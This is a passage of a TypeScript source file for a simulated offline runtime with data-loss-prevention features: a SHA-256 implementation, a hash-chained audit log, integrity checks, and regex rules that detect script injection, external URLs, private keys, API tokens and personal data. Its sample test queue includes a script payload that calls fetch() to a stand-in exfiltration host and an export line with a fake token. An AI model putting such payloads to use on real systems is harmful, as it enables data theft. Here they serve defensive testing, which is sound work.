/**
 * AI23N-RUNTIME + Z-PUCE-V9-DLP-CLOCH
 * Moteur d'exécution expérimental autonome, local et hors ligne.
 * Aucune dépendance externe, aucune transmission réseau, aucune exécution arbitraire.
 *
 * AVERTISSEMENT : Simulation expérimentale locale. Ne constitue ni une certification
 * officielle ni une preuve cryptographique sans validation indépendante.
 */

export type ModuleId =
  | 'CORE_ENGINE'
  | 'INPUT_GATE'
  | 'MEMORY_TRACE'
  | 'REASONING_LOOP'
  | 'DLP_GUARD'
  | 'INTEGRITY_CHECK'
  | 'BADGE_VERIFY'
  | 'AUDIT_LOG';

export type ModuleHealth = 'IDLE' | 'ACTIVE' | 'ALERT' | 'HALTED';

export type LoopPhase = 'IDLE' | 'PERCEPTION' | 'MEMORY' | 'REASONING' | 'ACTION' | 'FEEDBACK';

export type RuntimeLifecycle = 'STOPPED' | 'RUNNING' | 'QUARANTINE';

export type EventSeverity = 'INFO' | 'PASS' | 'WARN' | 'BLOCK' | 'ERROR';

export interface ModuleState {
  id: ModuleId;
  label: string;
  role: string;
  health: ModuleHealth;
  operations: number;
  lastTimestamp: string | null;
  lastNote: string;
  sealed: boolean;
}

export interface AuditEntry {
  seq: number;
  timestamp: string;
  cycle: number;
  phase: LoopPhase;
  module: ModuleId;
  severity: EventSeverity;
  message: string;
  prevHash: string;
  entryHash: string;
}

export interface DlpIncident {
  id: string;
  seq: number;
  timestamp: string;
  cycle: number;
  ruleId: string;
  ruleLabel: string;
  verdict: 'ALLOW' | 'REDACTED' | 'BLOCKED';
  severity: 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL';
  preview: string;
  source: string;
}

export interface MemoryFrame {
  cycle: number;
  timestamp: string;
  inputSummary: string;
  intent: string;
  actionOutcome: string;
  integrityHash: string;
}

export interface BadgeVerificationResult {
  badgeId: string;
  checkedAt: string;
  validSyntax: boolean;
  notExpired: boolean;
  checksumMatch: boolean;
  overallStatus: 'SIMULATION_VALIDE' | 'EXPIRE' | 'INVALIDE' | 'REVOQUE';
  issuerNamespace: string;
  expiresAt: string;
  roleClaim: string;
  computedDigest: string;
  disclaimer: string;
}

export interface IntegrityReport {
  checkedAt: string;
  baselineDigest: string;
  currentDigest: string;
  policyFrozen: boolean;
  tamperDetected: boolean;
  verifiedModules: number;
}

export interface RuntimeSnapshot {
  runtimeName: 'AI23N-RUNTIME';
  modulePackage: 'Z-PUCE-V9-DLP-CLOCH';
  mode: 'EXPERIMENTAL / LOCAL / OFFLINE';
  lifecycle: RuntimeLifecycle;
  currentPhase: LoopPhase;
  cycleCount: number;
  startedAt: string | null;
  lastTickAt: string | null;
  networkPolicy: 'OFFLINE_ISOLATED_ZERO_EXFIL';
  modules: Record<ModuleId, ModuleState>;
  auditLog: AuditEntry[];
  dlpJournal: DlpIncident[];
  memoryTrace: MemoryFrame[];
  lastBadgeResult: BadgeVerificationResult | null;
  integrity: IntegrityReport;
}

export const SIMULATION_DISCLAIMER =
  'SIMULATION EXPÉRIMENTALE LOCALE — Ne jamais considérer ces résultats comme une certification officielle ni comme une preuve cryptographique sans validation indépendante.';

/**
 * Implémentation SHA-256 pure en JavaScript natif (FIPS 180-4).
 * Fonctionne 100% hors ligne même en contexte file:// où crypto.subtle peut être restreint.
 */
export function sha256Hex(input: string): string {
  const bytes = new TextEncoder().encode(input);
  const k = new Uint32Array([
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
  ]);

  const bitLen = bytes.length * 8;
  const paddedLen = Math.ceil((bytes.length + 9) / 64) * 64;
  const padded = new Uint8Array(paddedLen);
  padded.set(bytes);
  padded[bytes.length] = 0x80;

  const view = new DataView(padded.buffer);
  view.setUint32(paddedLen - 8, Math.floor(bitLen / 0x100000000), false);
  view.setUint32(paddedLen - 4, bitLen >>> 0, false);

  let h0 = 0x6a09e667;
  let h1 = 0xbb67ae85;
  let h2 = 0x3c6ef372;
  let h3 = 0xa54ff53a;
  let h4 = 0x510e527f;
  let h5 = 0x9b05688c;
  let h6 = 0x1f83d9ab;
  let h7 = 0x5be0cd19;

  const w = new Uint32Array(64);
  const rotr = (x: number, n: number) => (x >>> n) | (x << (32 - n));

  for (let offset = 0; offset < paddedLen; offset += 64) {
    for (let i = 0; i < 16; i++) {
      w[i] = view.getUint32(offset + i * 4, false);
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }

    let a = h0;
    let b = h1;
    let c = h2;
    let d = h3;
    let e = h4;
    let f = h5;
    let g = h6;
    let h = h7;

    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const temp1 = (h + S1 + ch + k[i] + w[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const temp2 = (S0 + maj) >>> 0;

      h = g;
      g = f;
      f = e;
      e = (d + temp1) >>> 0;
      d = c;
      c = b;
      b = a;
      a = (temp1 + temp2) >>> 0;
    }

    h0 = (h0 + a) >>> 0;
    h1 = (h1 + b) >>> 0;
    h2 = (h2 + c) >>> 0;
    h3 = (h3 + d) >>> 0;
    h4 = (h4 + e) >>> 0;
    h5 = (h5 + f) >>> 0;
    h6 = (h6 + g) >>> 0;
    h7 = (h7 + h) >>> 0;
  }

  return [h0, h1, h2, h3, h4, h5, h6, h7]
    .map((v) => v.toString(16).padStart(8, '0'))
    .join('');
}

const SEALED_POLICY = Object.freeze({
  runtime: 'AI23N-RUNTIME',
  module: 'Z-PUCE-V9-DLP-CLOCH',
  maxInputLength: 512,
  maxAuditEntries: 300,
  maxMemoryFrames: 64,
  allowArbitraryCode: false,
  allowExternalNetwork: false,
  loopSequence: Object.freeze(['PERCEPTION', 'MEMORY', 'REASONING', 'ACTION', 'FEEDBACK'] as const),
});

interface BadgeRecord {
  id: string;
  namespace: string;
  role: string;
  expiresAt: string;
  revoked: boolean;
  secretSeed: string;
}

const LOCAL_TEST_BADGES: Readonly<Record<string, BadgeRecord>> = Object.freeze({
  'Z9-CERT-2026-ALPHA-01': {
    id: 'Z9-CERT-2026-ALPHA-01',
    namespace: 'ia22.core.cockpit.gemini',
    role: 'OPERATEUR_LOCAL_SANDBOX',
    expiresAt: '2027-12-31T23:59:59Z',
    revoked: false,
    secretSeed: 'LOCAL_EXPERIMENTAL_SEED_ALPHA',
  },
  'Z9-CERT-2026-AUDIT-02': {
    id: 'Z9-CERT-2026-AUDIT-02',
    namespace: 'ia22.audit.offline',
    role: 'LECTURE_JOURNAL_DLP',
    expiresAt: '2027-06-30T23:59:59Z',
    revoked: false,
    secretSeed: 'LOCAL_EXPERIMENTAL_SEED_AUDIT',
  },
  'Z9-CERT-2024-EXP-03': {
    id: 'Z9-CERT-2024-EXP-03',
    namespace: 'ia22.core.legacy',
    role: 'OPERATEUR_TEMPORAIRE',
    expiresAt: '2024-05-01T00:00:00Z',
    revoked: false,
    secretSeed: 'LOCAL_EXPERIMENTAL_SEED_EXP',
  },
  'Z9-CERT-2025-REV-04': {
    id: 'Z9-CERT-2025-REV-04',
    namespace: 'ia22.core.cockpit.gemini',
    role: 'ACCES_ETENDU_REVOQUE',
    expiresAt: '2027-01-01T00:00:00Z',
    revoked: true,
    secretSeed: 'LOCAL_EXPERIMENTAL_SEED_REV',
  },
});

const INJECTION_RULES: ReadonlyArray<{ id: string; label: string; pattern: RegExp }> = Object.freeze([
  { id: 'INJ-SCRIPT-TAG', label: 'Balise <script> détectée', pattern: /<\s*\/?\s*script\b/i },
  { id: 'INJ-EVENT-HANDLER', label: 'Attribut événementiel DOM (on*=)', pattern: /\bon[a-z]{2,20}\s*=/i },
  { id: 'INJ-JS-URI', label: 'Schéma URI javascript: / vbscript:', pattern: /(?:javascript|vbscript)\s*:/i },
  { id: 'INJ-CODE-EXEC', label: 'Primitive d’exécution dynamique (eval/Function)', pattern: /\b(?:eval|Function|setTimeout|setInterval)\s*\(/i },
  { id: 'INJ-DOM-TAG', label: 'Balise HTML active (iframe/object/svg)', pattern: /<\s*(?:iframe|object|embed|svg|link|style)\b/i },
  { id: 'INJ-DATA-HTML', label: 'Payload data:text/html interdit', pattern: /data\s*:\s*text\/html/i },
]);

const DLP_RULES: ReadonlyArray<{
  id: string;
  label: string;
  severity: 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL';
  action: 'REDACTED' | 'BLOCKED';
  pattern: RegExp;
}> = Object.freeze([
  {
    id: 'DLP-EXFIL-URL',
    label: 'Tentative de référence réseau externe (HTTP/WS)',
    severity: 'CRITICAL',
    action: 'BLOCKED',
    pattern: /\b(?:https?|wss?|ftp):\/\/[^\s]+/i,
  },
  {
    id: 'DLP-PRIVATE-KEY',
    label: 'Clé privée ou bloc PEM détecté',
    severity: 'CRITICAL',
    action: 'BLOCKED',
    pattern: /-----BEGIN\s+(?:RSA\s+|EC\s+|OPENSSH\s+)?PRIVATE\s+KEY-----/i,
  },
  {
    id: 'DLP-API-TOKEN',
    label: 'Jeton secret / clé API potentielle',
    severity: 'HIGH',
    action: 'REDACTED',
    pattern: /\b(?:AIza[0-9A-Za-z_-]{20,}|sk-[A-Za-z0-9]{16,}|ghp_[A-Za-z0-9]{20,}|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,})\b/,
  },
  {
    id: 'DLP-IBAN',
    label: 'Identifiant bancaire IBAN détecté',
    severity: 'HIGH',
    action: 'REDACTED',
    pattern: /\b[A-Z]{2}\d{2}[A-Z0-9]{11,26}\b/,
  },
  {
    id: 'DLP-EMAIL-PII',
    label: 'Adresse courriel personnelle (PII)',
    severity: 'MEDIUM',
    action: 'REDACTED',
    pattern: /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b/,
  },
]);

export const SAMPLE_SIGNAL_QUEUE: ReadonlyArray<{ label: string; payload: string }> = Object.freeze([
  {
    label: 'Télémétrie capteur local #01',
    payload: 'CAPTEUR_CLOCH_01: temperature=21.4C pression=1013hPa etat=NOMINAL',
  },
  {
    label: 'Validation politique isolation',
    payload: 'POLICY_PROBE: verifier_isolation_reseau_locale mode=offline',
  },
  {
    label: 'Flux contenant PII (test DLP)',
    payload: 'NOTIFICATION_OPERATEUR: contact=operateur.test@exemple.local compte=FR7630006000011234567890189',
  },
  {
    label: 'Tentative injection script (test sécurité)',
    payload: '<script>fetch("https://exfil.invalid/leak")</script>',
  },
  {
    label: 'Tentative exfiltration URL (test DLP)',
    payload: 'SYNC_EXPORT: target=https://external-relay.invalid/ingest token=sk-test1234567890abcdef',
  },
]);

function createInitialModules(): Record<ModuleId, ModuleState> {
  return {
    CORE_ENGINE: {
      id: 'CORE_ENGINE',
      label: 'CORE_ENGINE',
      role: 'Orchestrateur principal & boucle 5 phases',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'En attente de démarrage',
      sealed: true,
    },
    INPUT_GATE: {
      id: 'INPUT_GATE',
      label: 'INPUT_GATE',
      role: 'Validation syntaxique & blocage injections',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'Pare-feu d’entrée armé',
      sealed: true,
    },
    MEMORY_TRACE: {
      id: 'MEMORY_TRACE',
      label: 'MEMORY_TRACE',
      role: 'Mémoire tampon bornée des cycles locaux',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: '0 trame enregistrée',
      sealed: true,
    },
    REASONING_LOOP: {
      id: 'REASONING_LOOP',
      label: 'REASONING_LOOP',
      role: 'Évaluation déterministe par règles locales',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'Moteur logique sans eval()',
      sealed: true,
    },
    DLP_GUARD: {
      id: 'DLP_GUARD',
      label: 'DLP_GUARD',
      role: 'Contrôle des flux & masquage Z-PUCE-V9',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'Politique zéro-exfiltration active',
      sealed: true,
    },
    INTEGRITY_CHECK: {
      id: 'INTEGRITY_CHECK',
      label: 'INTEGRITY_CHECK',
      role: 'Empreinte SHA-256 & scellement modules',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'Scellement initial vérifié',
      sealed: true,
    },
    BADGE_VERIFY: {
      id: 'BADGE_VERIFY',
      label: 'BADGE_VERIFY',
      role: 'Vérification locale des badges simulés',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'Aucune vérification lancée',
      sealed: true,
    },
    AUDIT_LOG: {
      id: 'AUDIT_LOG',
      label: 'AUDIT_LOG',
      role: 'Journal horodaté chaîné par hachage',
      health: 'IDLE',
      operations: 0,
      lastTimestamp: null,
      lastNote: 'Chaîne de hachage initialisée',
      sealed: true,
    },
  };
}

export class AI23NRuntimeController {
  private state: RuntimeSnapshot;
  private baselineSignature: string;
  private tamperSimulated = false;
  private sequenceCounter = 0;
  private sampleCursor = 0;
  private listeners = new Set<(snap: RuntimeSnapshot) => void>();

  constructor() {
    this.baselineSignature = this.computePolicySignature(false);
    const now = new Date().toISOString();
    this.state = {
      runtimeName: 'AI23N-RUNTIME',
      modulePackage: 'Z-PUCE-V9-DLP-CLOCH',
      mode: 'EXPERIMENTAL / LOCAL / OFFLINE',
      lifecycle: 'STOPPED',
      currentPhase: 'IDLE',
      cycleCount: 0,
      startedAt: null,
      lastTickAt: null,
      networkPolicy: 'OFFLINE_ISOLATED_ZERO_EXFIL',
      modules: createInitialModules(),
      auditLog: [],
      dlpJournal: [],
      memoryTrace: [],
      lastBadgeResult: null,
      integrity: {
        checkedAt: now,
        baselineDigest: this.baselineSignature,
        currentDigest: this.baselineSignature,
        policyFrozen: Object.isFrozen(SEALED_POLICY),
        tamperDetected: false,
        verifiedModules: 8,
      },
    };

    this.recordAudit('INTEGRITY_CHECK', 'IDLE', 'INFO', `Initialisation locale AI23N-RUNTIME (${this.baselineSignature.slice(0, 12)}…)`);
  }

  private computePolicySignature(tampered: boolean): string {
    const manifest = JSON.stringify({
      policy: SEALED_POLICY,
      moduleIds: [
        'CORE_ENGINE',
        'INPUT_GATE',
        'MEMORY_TRACE',
        'REASONING_LOOP',
        'DLP_GUARD',
        'INTEGRITY_CHECK',
        'BADGE_VERIFY',
        'AUDIT_LOG',
      ],
      tamperedMarker: tampered ? 'MODIFIED_BY_TEST' : 'INTACT',
    });
    return sha256Hex(manifest);
  }

  public subscribe(listener: (snap: RuntimeSnapshot) => void): () => void {
    this.listeners.add(listener);
    listener(this.getSnapshot());
    return () => {
      this.listeners.delete(listener);
    };
  }

  private emit(): void {
    const snap = this.getSnapshot();
    this.listeners.forEach((fn) => {
      try {
        fn(snap);
      } catch {
        // Isolation d'erreur observateur
      }
    });
  }

  public getSnapshot(): RuntimeSnapshot {
    return {
      ...this.state,
      modules: Object.fromEntries(
        Object.entries(this.state.modules).map(([k, v]) => [k, { ...v }]),
      ) as Record<ModuleId, ModuleState>,
      auditLog: [...this.state.auditLog],
      dlpJournal: [...this.state.dlpJournal],
      memoryTrace: [...this.state.memoryTrace],
      lastBadgeResult: this.state.lastBadgeResult ? { ...this.state.lastBadgeResult } : null,
      integrity: { ...this.state.integrity },
    };
  }

  private touchModule(id: ModuleId, health: ModuleHealth, note: string): void {
    const mod = this.state.modules[id];
    mod.health = health;
    mod.operations += 1;
    mod.lastTimestamp = new Date().toISOString();
    mod.lastNote = note;
  }

  private recordAudit(
    module: ModuleId,
    phase: LoopPhase,
    severity: EventSeverity,
    message: string,
  ): void {
    this.sequenceCounter += 1;
    const timestamp = new Date().toISOString();
    const prevHash =
      this.state.auditLog.length > 0
        ? this.state.auditLog[0].entryHash
        : '0'.repeat(64);

    const payload = `${this.sequenceCounter}|${timestamp}|${this.state.cycleCount}|${phase}|${module}|${severity}|${message}|${prevHash}`;
    const entryHash = sha256Hex(payload);

    const entry: AuditEntry = {
      seq: this.sequenceCounter,
      timestamp,
      cycle: this.state.cycleCount,
      phase,
      module,
      severity,
      message,
      prevHash,
      entryHash,
    };

    this.state.auditLog = [entry, ...this.state.auditLog].slice(0, SEALED_POLICY.maxAuditEntries);
    const auditMod = this.state.modules.AUDIT_LOG;
    auditMod.operations += 1;
    auditMod.lastTimestamp = timestamp;
    auditMod.lastNote = `#${this.sequenceCounter} · ${entryHash.slice(0, 10)}…`;
    if (this.state.lifecycle === 'RUNNING') {
      auditMod.health = 'ACTIVE';
    }
  }

  public start(): void {
    if (this.state.lifecycle === 'RUNNING') return;
    if (this.state.lifecycle === 'QUARANTINE') {
      this.recordAudit('CORE_ENGINE', 'IDLE', 'BLOCK', 'Démarrage refusé : quarantaine active (intégrité compromise). Réinitialiser le scellement.');
      this.emit();
      return;
    }

    const now = new Date().toISOString();
    this.state.lifecycle = 'RUNNING';
    this.state.startedAt = now;
    (Object.keys(this.state.modules) as ModuleId[]).forEach((id) => {
      this.state.modules[id].health = 'ACTIVE';
    });

    this.touchModule('CORE_ENGINE', 'ACTIVE', 'Moteur démarré en mode local offline');
    this.recordAudit('CORE_ENGINE', 'IDLE', 'PASS', 'Démarrage de AI23N-RUNTIME + Z-PUCE-V9-DLP-CLOCH (mode offline)');
    this.verifyIntegrity();
    this.emit();
  }

  public stop(): void {
    if (this.state.lifecycle === 'STOPPED') return;
    this.state.lifecycle = 'STOPPED';
    this.state.currentPhase = 'IDLE';

    (Object.keys(this.state.modules) as ModuleId[]).forEach((id) => {
      if (this.state.modules[id].health !== 'ALERT') {
        this.state.modules[id].health = 'IDLE';
      }
    });

    this.touchModule('CORE_ENGINE', 'IDLE', 'Arrêt propre effectué');
    this.recordAudit('CORE_ENGINE', 'IDLE', 'INFO', `Arrêt du runtime après ${this.state.cycleCount} cycle(s)`);
    this.emit();
  }

  public verifyIntegrity(): IntegrityReport {
    const now = new Date().toISOString();
    const currentDigest = this.computePolicySignature(this.tamperSimulated);
    const policyFrozen = Object.isFrozen(SEALED_POLICY);
    const tamperDetected = currentDigest !== this.baselineSignature || !policyFrozen;

    this.state.integrity = {
      checkedAt: now,
      baselineDigest: this.baselineSignature,
      currentDigest,
      policyFrozen,
      tamperDetected,
      verifiedModules: tamperDetected ? 7 : 8,
    };

    if (tamperDetected) {
      this.state.lifecycle = 'QUARANTINE';
      this.state.currentPhase = 'IDLE';
      this.touchModule('INTEGRITY_CHECK', 'ALERT', 'Altération détectée — Quarantaine activée');
      this.touchModule('CORE_ENGINE', 'HALTED', 'Suspension automatique par INTEGRITY_CHECK');
      this.recordAudit(
        'INTEGRITY_CHECK',
        'IDLE',
        'ERROR',
        `ALERTE INTÉGRITÉ : divergence SHA-256 détectée (${currentDigest.slice(0, 12)} ≠ ${this.baselineSignature.slice(0, 12)}). Passage en QUARANTINE.`,
      );
    } else {
      this.touchModule(
        'INTEGRITY_CHECK',
        this.state.lifecycle === 'RUNNING' ? 'ACTIVE' : 'IDLE',
        `Empreinte conforme (${currentDigest.slice(0, 10)}…)`,
      );
      this.recordAudit('INTEGRITY_CHECK', 'IDLE', 'PASS', `Intégrité des 8 modules vérifiée (${currentDigest.slice(0, 12)}…)`);
    }

    this.emit();
    return this.getSnapshot().integrity;
  }

  public simulateTamperTest(): void {
    this.tamperSimulated = true;
    this.recordAudit('INTEGRITY_CHECK', 'IDLE', 'WARN', 'Simulation d’altération non autorisée injectée pour test de protection');
    this.verifyIntegrity();
  }

  public restoreIntegritySeal(): void {
    this.tamperSimulated = false;
    this.state.lifecycle = 'STOPPED';
    this.state.currentPhase = 'IDLE';
    (Object.keys(this.state.modules) as ModuleId[]).forEach((id) => {
      this.state.modules[id].health = 'IDLE';
      this.state.modules[id].sealed = true;
    });
    this.recordAudit('INTEGRITY_CHECK', 'IDLE', 'PASS', 'Scellement local restauré par l’opérateur');
    this.verifyIntegrity();
  }

  public runNextSampleCycle(): void {
    const sample = SAMPLE_SIGNAL_QUEUE[this.sampleCursor % SAMPLE_SIGNAL_QUEUE.length];
    this.sampleCursor += 1;
    this.processInput(sample.payload, sample.label);
  }

  /**
   * Exécute la boucle complète :
   * PERCEPTION → MEMORY → REASONING → ACTION → FEEDBACK
   */
  public processInput(rawInput: string, sourceLabel = 'ENTREE_MANUELLE'): void {
    try {
      if (this.state.lifecycle === 'QUARANTINE') {
        this.recordAudit('CORE_ENGINE', 'IDLE', 'BLOCK', 'Traitement refusé : runtime en quarantaine d’intégrité');
        this.emit();
        return;
      }

      if (this.state.lifecycle === 'STOPPED') {
        this.start();
      }

      this.state.cycleCount += 1;
      const cycle = this.state.cycleCount;
      const now = new Date().toISOString();
      this.state.lastTickAt = now;

      // 1. PERCEPTION (INPUT_GATE)
      this.state.currentPhase = 'PERCEPTION';
      const normalized = typeof rawInput === 'string' ? rawInput.trim() : '';
      if (!normalized) {
        this.touchModule('INPUT_GATE', 'ALERT', 'Entrée vide rejetée');
        this.recordAudit('INPUT_GATE', 'PERCEPTION', 'WARN', `[${sourceLabel}] Entrée vide rejetée par INPUT_GATE`);
        this.state.currentPhase = 'FEEDBACK';
        this.recordAudit('CORE_ENGINE', 'FEEDBACK', 'INFO', `Cycle #${cycle} clos sans exécution`);
        this.emit();
        return;
      }

      if (normalized.length > SEALED_POLICY.maxInputLength) {
        this.touchModule('INPUT_GATE', 'ALERT', `Dépassement taille max (${normalized.length})`);
        this.recordAudit(
          'INPUT_GATE',
          'PERCEPTION',
          'BLOCK',
          `[${sourceLabel}] Payload rejeté : ${normalized.length} caractères > limite ${SEALED_POLICY.maxInputLength}`,
        );
        this.state.currentPhase = 'FEEDBACK';
        this.emit();
        return;
      }

      for (const rule of INJECTION_RULES) {
        if (rule.pattern.test(normalized)) {
          this.touchModule('INPUT_GATE', 'ALERT', `Refus ${rule.id}`);
          this.recordAudit(
            'INPUT_GATE',
            'PERCEPTION',
            'BLOCK',
            `[${sourceLabel}] INJECTION BLOQUÉE (${rule.id}) : ${rule.label}`,
          );
          this.logDlpIncident(cycle, rule.id, rule.label, 'BLOCKED', 'CRITICAL', normalized, sourceLabel);
          this.state.currentPhase = 'FEEDBACK';
          this.touchModule('CORE_ENGINE', 'ACTIVE', `Cycle #${cycle} intercepté`);
          this.recordAudit('CORE_ENGINE', 'FEEDBACK', 'WARN', `Cycle #${cycle} interrompu par politique anti-script`);
          this.emit();
          return;
        }
      }

      const sanitized = normalized.replace(/[\u0000-\u001F\u007F]/g, ' ');
      this.touchModule('INPUT_GATE', 'ACTIVE', `Entrée validée (${sanitized.length} car.)`);
      this.recordAudit('INPUT_GATE', 'PERCEPTION', 'PASS', `[${sourceLabel}] Signal perçu et validé (${sanitized.length} car.)`);

      // 2. MEMORY (MEMORY_TRACE)
      this.state.currentPhase = 'MEMORY';
      const frameDigest = sha256Hex(`${cycle}|${now}|${sanitized}`);
      this.touchModule('MEMORY_TRACE', 'ACTIVE', `Trame #${cycle} indexée`);
      this.recordAudit('MEMORY_TRACE', 'MEMORY', 'INFO', `Inscription mémoire locale trame #${cycle} (${frameDigest.slice(0, 10)}…)`);

      // 3. REASONING (REASONING_LOOP - déterministe sans eval)
      this.state.currentPhase = 'REASONING';
      const reasoning = this.evaluateDeterministicRules(sanitized);
      this.touchModule('REASONING_LOOP', 'ACTIVE', `Intention : ${reasoning.intent}`);
      this.recordAudit('REASONING_LOOP', 'REASONING', 'INFO', `Décision déterministe : ${reasoning.intent} → ${reasoning.directive}`);

      // 4. ACTION (DLP_GUARD)
      this.state.currentPhase = 'ACTION';
      const dlpResult = this.inspectWithDlp(cycle, sanitized, sourceLabel);

      let actionOutcome = '';
      if (dlpResult.verdict === 'BLOCKED') {
        actionOutcome = `Flux bloqué par DLP_GUARD (${dlpResult.matchedRules.join(', ')})`;
        this.touchModule('DLP_GUARD', 'ALERT', `Blocage ${dlpResult.matchedRules[0]}`);
        this.recordAudit('DLP_GUARD', 'ACTION', 'BLOCK', actionOutcome);
      } else if (dlpResult.verdict === 'REDACTED') {
        actionOutcome = `Flux assaini localement (${dlpResult.matchedRules.join(', ')})`;
        this.touchModule('DLP_GUARD', 'ACTIVE', `Masquage ${dlpResult.matchedRules.length} motif(s)`);
        this.recordAudit('DLP_GUARD', 'ACTION', 'WARN', actionOutcome);
      } else {
        actionOutcome = `Action locale autorisée : ${reasoning.directive}`;
        this.touchModule('DLP_GUARD', 'ACTIVE', 'Flux conforme (ALLOW)');
        this.recordAudit('DLP_GUARD', 'ACTION', 'PASS', actionOutcome);
      }

      const frame: MemoryFrame = {
        cycle,
        timestamp: now,
        inputSummary: dlpResult.sanitizedPreview.slice(0, 96),
        intent: reasoning.intent,
        actionOutcome,
        integrityHash: frameDigest,
      };
      this.state.memoryTrace = [frame, ...this.state.memoryTrace].slice(0, SEALED_POLICY.maxMemoryFrames);

      // 5. FEEDBACK (CORE_ENGINE + INTEGRITY_CHECK)
      this.state.currentPhase = 'FEEDBACK';
      this.touchModule('CORE_ENGINE', 'ACTIVE', `Cycle #${cycle} achevé`);
      this.recordAudit('CORE_ENGINE', 'FEEDBACK', 'PASS', `Boucle PERCEPTION→MEMORY→REASONING→ACTION→FEEDBACK terminée (Cycle #${cycle})`);
      this.emit();
    } catch (error) {
      const msg = error instanceof Error ? error.message : 'Erreur inconnue';
      this.touchModule('CORE_ENGINE', 'ALERT', 'Exception capturée');
      this.recordAudit('CORE_ENGINE', 'FEEDBACK', 'ERROR', `Erreur capturée sans crash : ${msg}`);
      this.emit();
    }
  }

  private evaluateDeterministicRules(text: string): { intent: string; directive: string } {
    const lower = text.toLowerCase();
    if (lower.includes('capteur') || lower.includes('temperature') || lower.includes('pression')) {
      return { intent: 'LECTURE_TELEMETRIE_LOCALE', directive: 'ARCHIVER_MESURE_MEMOIRE' };
    }
    if (lower.includes('policy') || lower.includes('isolation') || lower.includes('offline')) {
      return { intent: 'CONTROLE_POLITIQUE_ISOLATION', directive: 'CONFIRMER_RESEAU_DESACTIVE' };
    }
    if (lower.includes('sync') || lower.includes('export') || lower.includes('http')) {
      return { intent: 'TENTATIVE_TRANSFERT_SORTANT', directive: 'SOUMETTRE_FILTRE_DLP_STRICT' };
    }
    if (lower.includes('badge') || lower.includes('cert')) {
      return { intent: 'INSPECTION_IDENTIFIANT', directive: 'ORIENTER_BADGE_VERIFY' };
    }
    return { intent: 'TRAITEMENT_DONNEE_LOCALE', directive: 'JOURNALISER_EXECUTION_SURE' };
  }

  private inspectWithDlp(
    cycle: number,
    text: string,
    source: string,
  ): {
    verdict: 'ALLOW' | 'REDACTED' | 'BLOCKED';
    matchedRules: string[];
    sanitizedPreview: string;
  } {
    const matchedRules: string[] = [];
    let verdict: 'ALLOW' | 'REDACTED' | 'BLOCKED' = 'ALLOW';
    let highestSeverity: 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL' = 'LOW';
    let masked = text;

    for (const rule of DLP_RULES) {
      const globalPattern = new RegExp(rule.pattern.source, rule.pattern.flags.includes('g') ? rule.pattern.flags : `${rule.pattern.flags}g`);
      if (globalPattern.test(masked)) {
        matchedRules.push(rule.id);
        masked = masked.replace(globalPattern, `[MASQUÉ:${rule.id}]`);
        if (rule.action === 'BLOCKED') {
          verdict = 'BLOCKED';
          highestSeverity = 'CRITICAL';
        } else if (verdict !== 'BLOCKED') {
          verdict = 'REDACTED';
          if (highestSeverity === 'LOW') highestSeverity = rule.severity;
        }
      }
    }

    const finalRuleId = matchedRules.length > 0 ? matchedRules[0] : 'DLP-CLEAN';
    const finalLabel =
      matchedRules.length > 0
        ? DLP_RULES.find((r) => r.id === finalRuleId)?.label ?? 'Règle DLP déclenchée'
        : 'Aucune donnée sensible ou exfiltration détectée';

    this.logDlpIncident(cycle, finalRuleId, finalLabel, verdict, highestSeverity, masked, source);

    return {
      verdict,
      matchedRules,
      sanitizedPreview: masked,
    };
  }

  private logDlpIncident(
    cycle: number,
    ruleId: string,
    ruleLabel: string,
    verdict: 'ALLOW' | 'REDACTED' | 'BLOCKED',
    severity: 'LOW' | 'MEDIUM' | 'HIGH' | 'CRITICAL',
    preview: string,
    source: string,
  ): void {
    const timestamp = new Date().toISOString();
    const incident: DlpIncident = {
      id: `dlp-${cycle}-${this.state.dlpJournal.length + 1}`,
      seq: this.state.dlpJournal.length + 1,
      timestamp,
      cycle,
      ruleId,
      ruleLabel,
      verdict,
      severity,
      preview: preview.slice(0, 140),
      source,
    };
